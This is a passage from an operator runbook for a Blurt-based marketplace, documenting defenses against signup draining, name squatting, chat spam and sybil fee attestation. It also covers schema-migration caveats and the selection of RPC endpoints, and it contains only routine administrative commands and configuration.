> "Consider setting MORPHIT_RELAY_SIGNUP_ENABLED=false while
> you investigate."

If neither triggers, the alert reports normal volume.

### Layer 7: High-value name policy

The first six layers bound the COUNT of signups an attacker can
extract. Layer 7 reduces the VALUE of each signup to the
attacker by refusing to register names that look like obvious
squatter targets. A determined attacker who exhausts the daily
ceiling now walks away with names like `usr-noob-2026` or
`bobtrades` — names with low resale value — instead of
`bitcoin`, `nike`, or `acct001`.

Six categories are recognized (in priority order):

1. **`short_name`** — name length ≤ threshold (default 4). Short
   names on Graphene-lineage chains are status symbols and
   sell for $50-$500 on secondary markets.
2. **`all_numeric`** — letter prefix followed entirely by digits
   and dashes (e.g., `a000000`). Pure enumeration value, no
   real-user appeal.
3. **`dictionary_brand`** — exact match against a curated list
   of ~100 well-known brand and crypto names (apple, google,
   bitcoin, nike, binance, etc.). Brands defensively buy these;
   squatters know it.
4. **`leet_brand`** — l33t-substituted brand (`m0nero`,
   `b1tcoin`). De-leet table: `0→o, 1→i, 3→e, 4→a, 5→s, 7→t,
   @→a`. Catches the lowest-effort obfuscation; not exhaustive.
5. **`common_dictionary`** — common English words with resale
   value (`money`, `wallet`, `news`, `media`, `premium`).
   Conservative list — focuses on nouns with clear identity-
   marketing value.
6. **`numeric_suffix`** — short prefix (≤4 chars) followed by
   EXACTLY 3 digits at the end (`usr001`, `bob-001`, `acct999`).
   Enumerator signature. Intentionally narrow — 4-digit suffixes are
   year-suffix forms (`bob-1990`, `sws2009`, `crypto-noob-2026`)
   which are legitimate user names; the cross-signup detector
   (Layer 8) catches actual enumeration patterns instead. (Before
   v1.24.9 a short name followed by a dashless year, such as
   `sws2009`, was wrongly read as `sws2` + `009` and refused.)

Configuration:

```ini
# strict (default) — block all six categories
# moderate — block only enumeration patterns (numeric / numeric_suffix);
#            allow brand/dictionary names through (only pick this if
#            you've decided your other defenses make brand-squatting
#            unprofitable)
# off — disable Layer 7 entirely (NOT recommended)
Environment="MORPHIT_RELAY_HIGHVALUE_NAME_POLICY=strict"

# Names this length or shorter trip the short_name category.
# Default 4 — blocks 3- and 4-char names.  Lower to 3 to allow
# 4-char.  Lower to 2 to disable short-name (still keeps brand/
# dictionary detection).
Environment="MORPHIT_RELAY_HIGHVALUE_SHORT_NAME_THRESHOLD=4"
```

When Layer 7 fires, the relay logs a structured
`highvalue_name_rejected` event with `classification` and
`policy` fields (never the attempted name). Since v1.24.9 the name
check the signup page runs as the user types
(`/v1/account/availability`) applies the same policy, so such a name
never shows as available; it answers `available: false, reason:
name_high_value`. A name refused at the claim anyway gets `400 name_high_value` with
the localized error message:

> "That name is reserved for legitimate-claim review. Try a
> longer or more personal name. If you have a legitimate claim
> to this exact name, contact the operator."

**Honest limits.** Layer 7 catches obvious squatter targets;
it doesn't (and shouldn't) catch every valuable name. A novel
phrase, a niche meme, or a legitimate but generic name that
isn't on the dictionary list will still pass. Operators
periodically reviewing recent registrations may want to add
to `RESERVED_NAMES` (in `apps/relay/src/policy/name.ts`) when
they spot patterns. False positives are also possible — a real
user named `nike` who uses Blurt would be rejected by Layer 7.
For those, the legitimate path is to direct-broadcast their
account creation to the chain (not via the relay), or to
contact an operator with a moderate policy.

### Layer 8: Sequential signup pattern detection

Layer 7 examines a single name in isolation. Layer 8 watches
for ENUMERATION patterns ACROSS recent successful signups
within the same /24 (IPv4) or /64 (IPv6) bucket. A pattern of
`account001`, `account002`, `account003` from the same bucket
is the signature of an automated drainer; Layer 8 refuses the
3rd one even though Layer 7 lets each individual name pass on
shape alone (long prefix).

Three patterns are detected:

1. **`sequential_numeric_suffix`** — same prefix, differing
   numeric suffix (`acct001`, `acct002`, ...).
2. **`sequential_alpha_suffix`** — same prefix, differing
   single-letter suffix (`accta`, `acctb`, `acctc`).
3. **`sequential_close_similarity`** — same long prefix even
   when the tail isn't strictly numeric/alpha (`userfoo01`,
   `userfoo02`).

State is in-memory, per-bucket, with a rolling window. A relay
restart resets the state — acceptable, since an attacker
mid-restart loses their accumulated history too.

Configuration:

```ini
# Enable / disable Layer 8 entirely.  Default true.  Set false
# only if you run a service that legitimately creates batched
# accounts.
Environment="MORPHIT_RELAY_SEQUENTIAL_DETECTOR_ENABLED=true"

# Rolling window in milliseconds.  Default 1 hour.  An attacker
# who paces signups beyond the window bypasses Layer 8 (but is
# still bounded by global daily ceiling, per-IP spacing, and
# Altcha PoW).
Environment="MORPHIT_RELAY_SEQUENTIAL_WINDOW_MS=3600000"

# Number of prior matching signups before the next is rejected.
# Default 2 — meaning the 3rd sequential signup is the one
# blocked.  Higher = more permissive (allows operators who
# legitimately batch-create some accounts to do so before
# hitting the limit).
Environment="MORPHIT_RELAY_SEQUENTIAL_THRESHOLD=2"

# Minimum prefix length for the close-similarity check.  Names
# sharing fewer characters than this aren't considered similar.
# Default 3.
Environment="MORPHIT_RELAY_SEQUENTIAL_MIN_PREFIX=3"
```

When Layer 8 fires, the relay logs a structured
`sequential_pattern_rejected` event with `reason` and
`matched_count` (how many recent signups matched) only. It never
logs the names or the visitor's network: the detector keys its
one-hour memory on a keyed hash of the /24 (/64 for IPv6) that is
regenerated at every restart, and keeps it in memory only. The user receives `429 name_sequential_pattern`:

> "Recent account creations from your network have followed a
> sequential pattern that suggests automation. Try a name that
> doesn't share a prefix with recent signups, or wait an hour
> and retry."

**Honest limits.** Per-bucket isolation means an attacker who
controls multiple /24 ranges (a residential-proxy pool with
diverse upstream) can sustain enumeration — but each bucket
only allows `threshold` matching signups before being cut off.
At default settings (threshold=2, window=1h, daily ceiling=50),
defeating Layer 8 requires ~25 distinct /24 buckets per day
just to fully consume the ceiling — well within reach for a
serious attacker but a meaningful capital cost. False
positives can occur for legitimate batch workflows (e.g., a
company onboarding several staff accounts simultaneously);
those operators can tune the threshold up or temporarily
disable.

### Tuning playbook during a suspected attack

1. **Flip the kill-switch.** On the relay's server:
   `sudo touch /var/lib/morphit-relay/SIGNUPS_DISABLED` (takes
   effect within a second, no restart). This stops the bleeding
   immediately with zero risk.
2. **Check the anomaly alert.** Was signup volume actually
   abnormal? If yes, you're under attack. If no, the
   low-balance alert was organic — top up and re-enable.
3. **Examine recent signups.** `blocks.blurtwallet.com` → your
   relay account → recent `account_create` ops. Look for
   similar naming patterns, sequential creation times, no
   follow-up on-chain activity after creation. Those are
   attacker signatures.
4. **Inspect Layer 7 + 8 rejection logs.** Search the relay's
   structured logs for `highvalue_name_rejected` and
   `sequential_pattern_rejected` events. Their volume, and
   the `classification` / `reason` fields, tell you what kind
   of names the attacker is trying. The logs carry no names
   and no addresses, on purpose: nothing on disk links a
   visitor's network to an account.
5. **Lower the ceiling** if you decide to re-enable but want
   tighter guardrails: `MORPHIT_RELAY_SIGNUP_DAILY_CEILING=20`
   (or whatever feels safe).
6. **Lower the altcha trigger count** to `2` if you think the
   attacker is using 2 invites per IP to stay under the PoW
   gate.
7. **Tighten Layer 7 + 8 if you've been running on `moderate`
   policy.** Switch `MORPHIT_RELAY_HIGHVALUE_NAME_POLICY=strict`
   if it isn't already. Lower the sequential threshold to 1
   (`MORPHIT_RELAY_SEQUENTIAL_THRESHOLD=1`) so the SECOND
   sequential signup is the one blocked, not the third.
8. **Re-enable.** `sudo rm /var/lib/morphit-relay/SIGNUPS_DISABLED`
   (and, if you also set `MORPHIT_RELAY_SIGNUP_ENABLED=false` in
   `/etc/morphit/relay.env`, set it back to `true` and restart).
9. **Watch for 24-48h.** Anomaly alerts will tell you if the
   attacker is still at it.

### Honest limits of this defense

A determined attacker with a large residential-proxy pool AND
the willingness to solve PoW challenges at scale can still
drain up to the daily ceiling. What you DON'T have:

- **Unlimited signups**: ceiling caps it.
- **Zero-friction drain**: per-IP + Altcha forces cost.
- **Undetected drain**: the anomaly detector raises the flag.
- **Unstoppable drain**: the kill-switch is one `touch` away.
- **Fee-spike drain**: above 1.5× the configured fee the relay
  creates no accounts at all.
- **Squatter-resellable names**: Layer 7 + 8 mean an attacker
  who DOES drain the ceiling walks away with names that have
  little resale value (long-prefix non-brand names that
  weren't in any sequential pattern).

What you DO have is exposure capped at `(ceiling × fee)` per
day. At 50/day × ~$0.20/fee that's a **$10/day maximum
financial loss** for an attacker who fully defeats every layer.

The economic argument before Layers 7 + 8 was "an attacker
might burn $10/day to acquire $X in resaleable names + the
satisfaction of the disruption." With Layers 7 + 8 in place,
the resaleable-names component drops sharply because the
attacker cannot get short, brand, or sequential names at all.
This shifts the attacker's cost-benefit: they're paying $10/day
for low-value names, against an operator whose response
bandwidth (kill-switch flip, ceiling adjustment) is ~30 seconds.
The attack becomes uneconomic for any motive other than pure
disruption.

For a stronger defense requiring cryptographic assurance (not
just friction + detection), you'd need a shared-secret scheme
where the frontend embeds a server-issued token at build time
and the relay validates it. That's future work; the current
stack gets you "cannot be catastrophically harmed," which is
the operational target.

## 19. Chat anti-spam (Finding H) — operational reference

The chat handler enforces a three-layer defense against
unsolicited message floods. Each layer is a runtime gate
that doesn't require operator intervention; this section
exists so you can diagnose user reports like "why was my
message rejected" or "why does this person need to pay to
message me."

**Layer 1 — block list.** A user blocks another via a
`morphit_block_v1` custom_json op. The `blocks` table
records the (blocker, blocked) pair. The chat handler
rejects `recipient_blocked_sender` before the INSERT.
Blocks are public on-chain (anyone scraping Blurt sees
them) but the UI never surfaces "you are blocked by @X" to
the blocked party — that would turn a defensive signal
into a provocation.

**Layer 2 — stranger-fee admission.** First-contact
messages between two accounts that have never exchanged
require either (a) a prior admitted message in either
direction, (b) a paid `morphit_stranger_fee_v1` op carrying
a BLURT transfer to @morphit-fees with memo binding
`morphit-stranger:<recipient>`. The memo binding prevents a
single paid transfer from admitting conversations with
multiple peers. The base fee is **5 BLURT** (~$0.01 at
current BLURT prices), and it **escalates by doubling** for
rapid repeat stranger-messaging: 1× for the first stranger
fee inside a rolling 5-minute window, 2× for the second, 4×
for the third, … capping at 128× (640 BLURT) from the 8th
onward. A single genuine first-contact stays cheap; a burst
of unsolicited first-contacts to many peers gets expensive
fast. The BLURT base and the doubling schedule are fixed in
indexer code — **operators cannot configure them** (this is
intentional: a lax operator lowering the fee would undercut
the anti-spam economics across the whole ecosystem).

**Layer 3 — rate limits.** Two caps on "recipient has not
yet replied" conversations: fan-in (≤20 unique never-
replied senders per recipient per rolling 24h) and
per-pair no-reply cap (≤50 messages from one sender to a
non-replying recipient, ever). A single reply from the
recipient lifts both caps for the pair forever.

**Layer order.** Block check runs first (blocked senders
shouldn't push legit toward the fan-in cap), then
admission, then rate limits. A blocked sender's stranger-
fee payment is still accepted by the stranger_fees
handler (fees and admission are decoupled for auditability),
but their chat messages still won't reach the recipient.

**Diagnosing support tickets.** If a user says "my message
was rejected":
- Query `blocks` — has anyone blocked this sender-recipient
  pair?
- Query `chat_messages` — is there prior exchange between
  them? If no, does `stranger_fees` have a row for
  (sender, recipient)?
- Check the conversation message count for the sender's
  24h fan-in and per-pair accumulation.

None of these are operator-adjustable — the gates are
protocol-level. If a user is legitimately stuck, direct
them to (a) unblock if blocked, (b) pay the stranger fee
if first contact, (c) wait for the recipient to reply to
lift the rate caps.

### Chat head-block fast path (sub-6s delivery) — ADR-0048

New chat messages appear in an open conversation within a
few seconds instead of waiting ~45–60s for Blurt's
last-irreversible block. A separate scanner tails the chain
HEAD and streams new chat messages over SSE; the normal
poller (which only applies irreversible blocks) is
unchanged and stays the sole source of truth for chat
history and everything else.

**Always on — there is no off switch** (v1.7.0, ADR-0051). The
scanner writes no message state (only notification queue rows,
below), so the worst a broken fast
path can do is fail to make things fast; there is nothing to
protect you from, and nobody prefers slow. The old
`MORPHIT_INDEXER_CHAT_FASTPATH_ENABLED` was **removed, not
renamed** — if it is still in your env file it is now inert and
can be deleted.

One knob remains, in `/etc/morphit/indexer.env`:

```
MORPHIT_INDEXER_FASTPATH_INTERVAL_MS=1000 # default 1000 (2000 before v1.21.14)
```

Raise it to reduce head-poll traffic on a straining node; lower
it for tighter latency. The scanner runs at a fixed rate: the
next poll is due one interval after the last one started, however
long that one took.

- It **never writes your data** — it reads the block feed and
  a few tables and emits in-process SSE. Its only writes are
  notification queue rows: a `push_pending` row for a message or
  review that passes its notification gate (deduped with the
  durable path's on the transaction id), and an
  `offline_notify_pending` row per conversation thread for a user
  with a confirmed offline-notice address. A crash in it cannot
  affect the durable poller or your data.
- It shows chat messages, order status changes and new reviews
  live, and enforces the **block list** for chat (a blocked
  sender's message is never streamed, failing closed on any DB
  error), including a block op it has just seen in a head block
  and the durable list does not have yet. It checks each op's
  signature against the signer's posting key; when that key
  needs a chain read (an account with no row here, or a key not
  yet confirmed), the message is looked at again after 0.75 s,
  then 2 s and 4 s later. It does not re-run the stranger-fee /
  rate-limit gates for display — the durable pass still enforces those
  for stored history, so a stranger's message can flash up
  live in an open conversation for a few seconds before it fails
  to persist. That is bounded and intentional; the block list,
  the one gate whose bypass would matter, is always enforced. A
  push, an inbox badge or a replay into a conversation opened
  later needs the notification gate: an earlier reply, a response
  to the recipient's own live order, or (since v1.21.14) a sender
  the recipient has already admitted — a stored message, or a
  stranger fee recorded or just seen at the head.
- If a head block is later orphaned by a fork, a message
  shown live simply never lands in durable history. Fine for
  chat; this is exactly why orders and fees are **not** on
  this path.
- Extra RPC: one read of the next block per interval (~60/min
  at 1s, most answered "not yet"), plus a head-number read after
  each new block (~20/min) and on one idle poll in ten. Raise the
  interval to reduce load, lower it for tighter latency.

**No off switch.** Fast chat can't be disabled — the old
`..._ENABLED` flag was removed in v1.7.0 (ADR-0051). The one
knob is `MORPHIT_INDEXER_FASTPATH_INTERVAL_MS` above: raise it
to shed head-poll RPC load, lower it for tighter latency. (The
scanner writes no message state, so there's nothing to protect
against by turning it off — a broken fast path can only fail
to make things fast.)

**Checking status.** The simplest check is the node-health
view — `sudo morphit-ops health` (menu: "Node health — indexer, relay, system, services, canary") — which
shows a **Fast path:** line right below the price feeds:
`keeping up @ head block N (M delivered)` (or `— K block(s)
behind head`) when it's live and current, `lagging — K blocks
behind head` if it has fallen behind, `tailing — head not
established yet` just after a restart, or `status unavailable
(older indexer build)` against a pre-fast-path indexer. There
is no "off" state — it's always on. Under the hood that comes
from an operator-only top-level `fastpath` block on
`/v1/health` (`{running, scannedHead, emitted, lastError,
lastErrorAt}` — renamed from `chat_fastpath`, and the
`enabled` field dropped, in v1.7.0), gated on the same
`X-Morphit-Local-Health` header the public edge strips — the
same gate as the per-source `price_feeds` block, so a public
caller can't see it. (It is deliberately NOT in the
`?verbose=1` diagnostics block, so the node-health view —
which doesn't pass `verbose=1` — always sees it.)

**Block check (v1.20.2, report-only).** Below the fast path,
`morphit-ops health` shows a **Block check:** line. For every block
it applies, the indexer recomputes the transactions' merkle root,
the block id and the link to the block before (the chain's own
hashes, from Steem's `calculate_merkle_root` and
`signed_block_header::id`) and compares them with what the RPC
node served. It only COUNTS — nothing is refused — because the
recomputation depends on serializing every Blurt operation exactly,
which had to be proven on real blocks first. `all N blocks matched`
is what a healthy node shows; `N block(s) did NOT match` is the
loud case (the journal has `block_verify_problem` lines with the
block numbers); `not checkable by this version yet (…)` names
operations this version cannot serialize, which is this version's
gap, not a bad block. Once live nodes show zero mismatches, a
later release enforces it (with a two-operator anchor per
window). Source: `apps/indexer/src/blurt/blockVerify.ts`; the
counts are the operator-only `block_check` block of `/v1/health`.

**Upgrade note.** Fast chat is on for every instance (no off
switch since v1.7.0), so a normal `morphit-ops upgrade` carries
it forward automatically — confirm afterward with the **Fast
path:** line in `morphit-ops health`. The matching client-side
dedupe ships in the same release, so both halves deploy
together — no partial-deploy window. A browser tab still on a
pre-upgrade frontend could briefly show a message twice until
it reloads; harmless and self-healing.

## 20. Attestation phase transition (Finding I)

Finding I mitigates a sybil-attack path on BTC/XMR fee
attestation by requiring each attestor to meet loyalty
or age (≥30 days on the Blurt chain) thresholds. The
gate has two phases. For attestations in blocks before
2026-11-01 00:00 UTC each node used the one its
`MORPHIT_INDEXER_ATTESTATION_PHASE` setting names; from then on
every node uses `'launch'` (below).

**The loyalty threshold** is ≥100 BLURT cumulative paid to
the **canonical Morphit treasury** in listing fees. Only the
treasury's share counts: the operator's share can go to an
account the payer controls (anyone can register an operator
that names itself as the fee recipient). A fee on a federated
instance sends 10% to the treasury, so this is about 1,000
BLURT of fees there; on the canonical instance, 100 BLURT.
This measure applies to attestation ops in blocks stamped from
2026-11-01 00:00 UTC (the consensus-v2 activation time) on; earlier ops keep the old measure (all
fee legs). The treasury-share counter itself only counts fees paid from that
time on (older fees are not stored leg by leg anywhere chain-derived), so on
2026-11-01 it starts at 0 for every account: under `'launch'` attestors then
qualify by age alone until they have paid again (the query below reads the
same counter).

**`'launch'` (OR gate).** An attestor qualifies
by meeting **either** loyalty OR age. This is the
ecosystem-bootstrap mode. Be clear about what it means: an
account at least 30 days old qualifies **without paying
anything**, so aged sock accounts cost an attacker nothing
but time.

**`'steady'` (AND gate).** Attestor must
meet **both** loyalty AND age: 30 days AND the treasury-share
threshold above for every sock account.

**From 2026-11-01 00:00 UTC the phase is the same on every node
(v1.21.18).** Whether an attestation is recorded decides an order's
fee status, which every node must agree on. So for attestations in
blocks stamped from that time on (by the chain's block time, not your
server's clock), every node uses `'launch'`, whatever
`MORPHIT_INDEXER_ATTESTATION_PHASE` says. The setting now only decides
attestations in older blocks, so history keeps the verdicts every node
already recorded. `GET /v1/attestor-eligibility/<account>` reports the
phase the next attestation will be judged by (`launch` once the chain
has passed that time).

There is nothing to flip any more. Moving the federation to `'steady'`
needs a Morphit release that changes the rule for everyone, with its
own start time; the old steps (change the setting on each node, restart
the indexer) no longer change anything from 2026-11-01. For planning that
move, this counts the accounts that already meet BOTH gates (on your
server):

```sh
sudo -u postgres psql -d morphit_indexer <<'SQL'
SELECT COUNT(*) AS eligible_for_steady
  FROM accounts a
  LEFT JOIN account_loyalty al ON al.account = a.name
 WHERE a.created_block_time <= NOW() - INTERVAL '30 days'
   AND COALESCE(al.canonical_blurt_paid, 0) >= 100;
SQL
```

Leaving `launch` for good means any patient attacker can still
sybil-attest their own orders with two ≥30-day-old accounts that are
not linked to the poster. The OR gate is a bootstrap mode, not a
permanent posture.

### v1.18.0 — marketplace hardening (fees, reviews, federation)

These are local indexing rules. The on-chain op formats are unchanged, and
there is no new environment variable. Every node running v1.18.0 reaches the
same verdict from the same chain data and the same explorer answers.

**BTC/XMR fee attestation.** Until this release, a made-up BTC txid that every
explorer answered with 404 ended up as `pending_external`. The poster and one
aged second account could then attest it into `verified_by_attestation`: a
free, public, "fee-paid" listing, repeatable forever. Now:

- **404 means missing.** When a quorum of explorers answers 404, the fee is
  `missing`. The quorum is the same `*_MIN_SUCCESSFUL_RESPONSES` count a
  payment needs to verify. One 404 while another explorer is down still means
  `pending_external`.
- **The poster cannot attest.** A poster attesting their own order is
  rejected with `attestor_is_poster`. It takes **two** attestors who are
  independent of the poster. An account the anti-review-ring signals have
  flagged as a pair with the poster (`related_accounts`,
  `suspicious_reciprocity`) does not count. From 2026-11-01 00:00 UTC (by
  the newest attestation's block time; v1.21.18) every node counts this the
  same way, from chain data only: an attestor does not count when the same
  account created both it and the poster (an instance's relay, which creates
  all its users' accounts, does not count as such) and their first Morphit
  activity was within five minutes of each other (Signal A), or when, within
  one week, the two gave each other at least three high-star reviews each way
  and reviewed nobody else (Signal B).
  Your own flag clearances, and which relay is yours, no longer change
  whether an order counts as paid.
- **New BTC/XMR orders are verified outside the block.** An order paid by a
  BTC or XMR txid is stored as `pending_external` when its block is indexed;
  the explorer check runs afterwards, outside the block transaction — within
  about 30 seconds for a new order (at most 10 explorer lookups per 30
  seconds), then by the regular re-check below.
- **Pending fees are re-checked.** Every 10 minutes the indexer re-runs the
  explorer check on live BTC/XMR orders that are:
  - `pending_external`,
  - `verified_by_attestation`, or
  - `missing` and less than 24 hours old.

  Each pass makes at most 25 explorer lookups, and checks any one order at
  most once every 30 minutes. If the explorer confirms the payment, the order
  becomes `verified`. If it reports an underpayment, `underpaid`. If it
  answers that the tx does not exist, `missing`. If it has no answer, the
  attestation rule decides between `verified_by_attestation` and
  `pending_external`. Look for `fee_status_rechecked` in the indexer log.

- **BTC/XMR fees stay flat-rate.** The Sybil tier (a rising fee per extra
  order) is still not applied to them, as ADR-0011 §6 specifies. Changing
  that is a design decision, not a local fix.

**A reused fee txid is now visible.** An order that claims a BTC/XMR txid
already claimed by another order is stored with `fee_status = 'reused'`. The
user sees why in My Orders. Before, the insert failed on the txid uniqueness
index and the order silently had no row at all. The row stores no txid, so it
cannot collide. The txid is in the `fee_tx_reused` log line.

**Trade counts and reviews.**

- A completed order adds to `trade_count` only if its fee is `verified` or
  `verified_by_attestation`.
- A free first-buy waiver order credits its owner, never a named
  counterparty.
- A waiver order cannot be cited by a review, and never triggers the relay's
  welcome bonus. The bonus is paid only when the cited order is the
  subject's own paid order.

**Federation directory.**

- **Ownership of an origin.** If an origin was first registered by account A
  and later by account B, the origin itself decides who owns it. Whichever of
  them its `/v1/instance` names as `relay_account` gets the directory row,
  instead of the real operator being shown as `mismatch`. Look for
  `origin_ownership_confirmed` in the log. An origin that names an account
  which never registered it is still a `mismatch`.
- **New registrations cannot crowd out existing peers.** At most 20
  never-probed registrations are probed per scan, oldest registration first.
  Peers already in the directory are always re-probed on schedule.

**Operator tags.** A new registration is refused with `tag_reserved` if its
tag is a reserved name or a look-alike of one (`m0rphit`, `rnorphit`), or if
it starts with a reserved name followed by `-`, `.` or `_` (`morphit-io`,
`agorise-node`). A tag that only contains a brand, like `mymorphit` or
`morphitlat-relay`, is still accepted. The owner of a reserved name may build
tags on it. A tag you already hold keeps working. `morphit-ops register`
still checks only exact names before broadcasting.

**Hidden-only price.** The federated median now takes one sample per peer
_operator_, the latest from each. Samples from origins no longer in the
directory are ignored. The median is also clamped to within ±15%
(`FEE_PRICE_TOLERANCE`) of the price implied by the chain-pinned fee amount.
The peer-disagreement monitor uses the same one-sample-per-operator rule. The
post page never quotes a fee outside the chain-pinned amount ±15%.

**MCP.** `morphit_get_listing` returns only live listings with a verified fee.
It says the listing's terms are untrusted user content. It also reads the
indexer's `{ items }` response. It used to look for `rows`, so it never found
a listing.

**What happens to rows your indexer already has:**

- **Read-time rules apply at once, with no re-index.** These are trade counts,
  review citations, the MCP gate, the price median, directory ownership (on
  the next probe) and the probe-queue cap.
- **Orders already `verified_by_attestation`** are re-derived by the re-check.
  It starts within 10 minutes of the upgrade and works through 25 orders per
  pass, oldest first. One the explorers now say does
  not exist becomes `missing`. One whose attestations no longer meet the new
  rule, for example because the poster was one of the two, goes back to
  `pending_external`. It returns to the orderbook once the explorers confirm
  the payment. Orders already `pending_external` are re-checked the same way.
- **Orders already `missing` or `underpaid`** keep their status, except BTC/XMR
  orders less than 24 hours old, which are re-checked.
- **Reviews and bonuses already recorded** are not undone. A review that cited
  a waiver order stays, and a welcome bonus already queued or paid stays.
- **Waiver orders' trade credits** stop counting for the counterparty at once,
  because trade counts are computed at read time.
- **A victim order that previously vanished because of a reused txid** does
  not reappear on its own. It only reappears after a re-index from chain
  history.

No migration is needed.

## 20b. Schema v39 upgrade note — chat read-state is re-keyed, and the indexer cannot be rolled back over it

`morphit-ops upgrade` applies this automatically at indexer
start-up; there is nothing for you to run by hand and no new
environment variable.

**What it does.** `chat_read_state` gains an `order_permlink`
column and its primary key becomes
`(reader_account, peer_account, order_permlink)`. Chat read
receipts are now per *discussion* — one per (peer, order) —
rather than one per peer, so reading one conversation with
someone no longer marks every other conversation with that
same person as read.

**Existing rows are safe.** Every row written before this
migration was, by definition, an acknowledgement covering the
whole peer, so the column's `DEFAULT '*'` backfills them with
exactly that meaning. Nobody's inbox lights up unread on
upgrade day.

**Table size.** One row per (reader, peer) — small. The
`ADD PRIMARY KEY` rebuilds that index while holding an
`ACCESS EXCLUSIVE` lock on the table. On any realistic
instance this is well under a second, and only chat read
receipts touch the table.

> ### ⚠ DOWNGRADE HAZARD
>
> An indexer older than v39 writes read receipts with
> `ON CONFLICT (reader_account, peer_account)`. That
> constraint no longer exists after this migration, and
> Postgres will reject the statement with *"no unique or
> exclusion constraint matching the ON CONFLICT
> specification"*.
>
> **Rolling the indexer back to a pre-v39 build after this
> migration has run will break chat read receipts** until you
> roll forward again. Nothing else is affected: messages,
> orders, and the orderbook are untouched. If you must roll
> back and stay there, restore the database from the backup
> taken before the upgrade.

## 21. Schema v17 upgrade note — brief orderbook sequential-scan window

When deploying an indexer build that includes schema-v17,
the migration runs a `DROP INDEX` + `CREATE INDEX` on the
`orders_verified_live_idx` → `orders_live_established_idx`
replacement. Postgres partial-index predicates are immutable,
so this is the only way to widen the filter to include
`verified_by_attestation`.

**Expected behavior:** the migration runs inside a
transaction. For the few seconds between DROP and
CREATE, orderbook queries fall back to a sequential
scan. Not using `CREATE INDEX CONCURRENTLY` because the
migration system wraps each migration in a transaction
for atomicity — CONCURRENTLY can't run inside a
transaction.

**At Morphit's scale** (indexer-sized, not exchange-scale)
the recreate completes in seconds. Operators running
unusually large orders tables (e.g. after months of
accumulation without VACUUM) should be aware that they'll
see a brief write lock + a few-second orderbook latency
spike during the deploy window.

**If the migration takes long enough to matter**, the
workaround is to run the equivalent SQL manually with
`CREATE INDEX CONCURRENTLY` BEFORE starting the indexer
with the new code, then comment out the v17 migration
registration in `migrations.ts` for that deploy only.
This is an expert-operator escape hatch; most deploys
don't need it.

## 22. Choosing Blurt RPC endpoints

Morphit's servers call Blurt RPC endpoints in two places.
Visitors' browsers call none: every page's CSP is
`connect-src 'self'`, and every chain read, every broadcast
and the daily release check (`POST /v1/chain/agreed`) go to
this instance, whose indexer and relay talk to the RPC
operators for them. The nodes see your instance, never a visitor, and
there is no browser-side list to maintain.

| Component | Purpose | Config |
|---|---|---|
| Relay | Broadcasts user-signed ops, pays per-op BLURT fees | `MORPHIT_RELAY_BLURT_RPC` env var (comma-separated) |
| Indexer | Follows the block stream; answers visitors' chain reads, broadcasts and release check | (indexer's own env, see ADR-0010 deployment notes) |

Each component has its own rotation logic (latency-based
pick with cooldown on failure). The default lists are
seeded from witnesses who were reliably serving a public
RPC endpoint at Morphit launch time.

### When to revisit your endpoint list

- A witness retires their public RPC (node goes offline
  permanently).
- A new high-quality RPC node becomes available in your
  region (latency win).
- Your relay's logs show one endpoint consistently
  timing out despite being up from your monitoring
  perspective (e.g. the endpoint has started
  geo-filtering or CGNAT-filtering).
- After a Blurt network upgrade — older nodes may lag
  in shipping the new version and return stale data.

### How to update your indexer's RPC list

The indexer reads `MORPHIT_INDEXER_RPC_ENDPOINTS` from
`morphit.env` at startup.  Three ways to change it, from
easiest to most low-level:

1. **`morphit-ops edit`** (recommended for an existing instance).
   The wizard's edit flow now includes "Blurt RPC endpoints"
   in its menu of editable sections.  It validates the list
   (https-only, dedup, well-formed URLs), backs up the
   previous version of `morphit.env` to a timestamped
   `.bak-` file, and writes atomically.  Available only
   when `morphit.env` exists at the repo root — operators
   who deploy via Docker/SystemD `Environment=` directives
   instead won't see this option.

   (Don't remember the subcommand?  Run bare `sudo morphit-ops`
   on the server — and pick **Edit settings → Blurt RPC
   endpoints** from the menu.  The menu lists every action with
   a one-line description; non-interactive/piped runs still
   print help as before.)

   The **`morphit-ops init`** wizard (fresh setup) also
   prompts for the RPC list as its 19th step
   (older this prompt was missing and
   operators silently got hardcoded defaults).  Press
   Enter to accept the bundled defaults, or paste a
   comma-separated list of your preferred endpoints.

   **Save-as-you-go / resume.**  The wizard records your
   NON-SECRET answers as you go to `~/.morphit-init-progress.json`
   (written mode 0600).  If a run is interrupted, re-running
   `morphit-ops init` detects that file and offers to resume from
   it — reusing your saved answers and re-asking only the two
   things deliberately NEVER written there: the **database
   connection string** (it embeds the DB password) and the
   **relay's active key**.  Those re-prompts exist because a
   private key / DB password sitting in a predictable home-dir
   file after an interrupted run would be a dangling secret; the
   progress type structurally omits both and `saveProgress` hard-
   strips them as defense-in-depth (regression-guarded by
   `init-progress-smoke`).  The file is deleted automatically once
   setup completes successfully, or when you choose "start fresh".

2. **Edit `morphit.env` by hand.**  Find the
   `MORPHIT_INDEXER_RPC_ENDPOINTS=` line and replace the
   comma-separated value.  Same atomic-replace discipline
   applies if you care about durability — write to
   `morphit.env.tmp`, then `mv morphit.env.tmp morphit.env`
   so a crash mid-edit doesn't leave a half-written file.

3. **Do not use systemd `Environment=` for this.** The
   shipped units source `/opt/morphit/morphit.env`, then
   `morphit.config.env`, then `/etc/morphit/indexer.env`
   inside `ExecStart`, last one wins, so any value in those
   files overrides an `Environment=` line. Edit the file.

**After ANY change**: the indexer must restart to pick up the
new values. `morphit-ops edit` and `alt-address` now OFFER to do
this for you (press Enter at the prompt); for a hand-edit of the
env file, restart it yourself:
```sh
sudo systemctl restart morphit-indexer
```
Watch journald for the `starting` log line confirming the
new endpoint count, then for the first successful block
poll.  If the indexer fails to start, the log will tell
you which endpoint refused — fix that one and restart.

### How to evaluate candidate nodes

Morphit's built-in rotators (indexer and relay) handle
runtime health-based selection. What it DOESN'T do is help you pick which
endpoints to seed the list with in the first place. For
that, a community-run tool is the fastest path:

**@nalexadre's Blurt Nodes Checker** — a library that
periodically probes every known Blurt RPC endpoint and
scores them on availability, response time, block-lag,
and Nexus compatibility. The checker drives the live
node list BeBlurt uses in its frontend.

- Article (2026-04): [Blurt Nodes Checker 2.2.0: from
  smart scoring to adaptive
  monitoring](https://blurt.blog/blurt-101010/@nalexadre/blurt-nodes-checker-from-smart-scoring-to-adaptive-monitoring-1777039040219)
- Source: <https://gitlab.com/beblurt/blurt-nodes-checker>
  (GPLv3+)
- Published as `@beblurt/blurt-nodes-checker` on npm

Morphit **does not** ship this library as a dependency
— visitors' browsers never contact a node, and the
indexer's and relay's rotators handle runtime failover
without needing an RxJS-based monitor inline. But as an operator picking
which endpoints to put in your config, the checker's
live scoring output is a better signal than guessing.

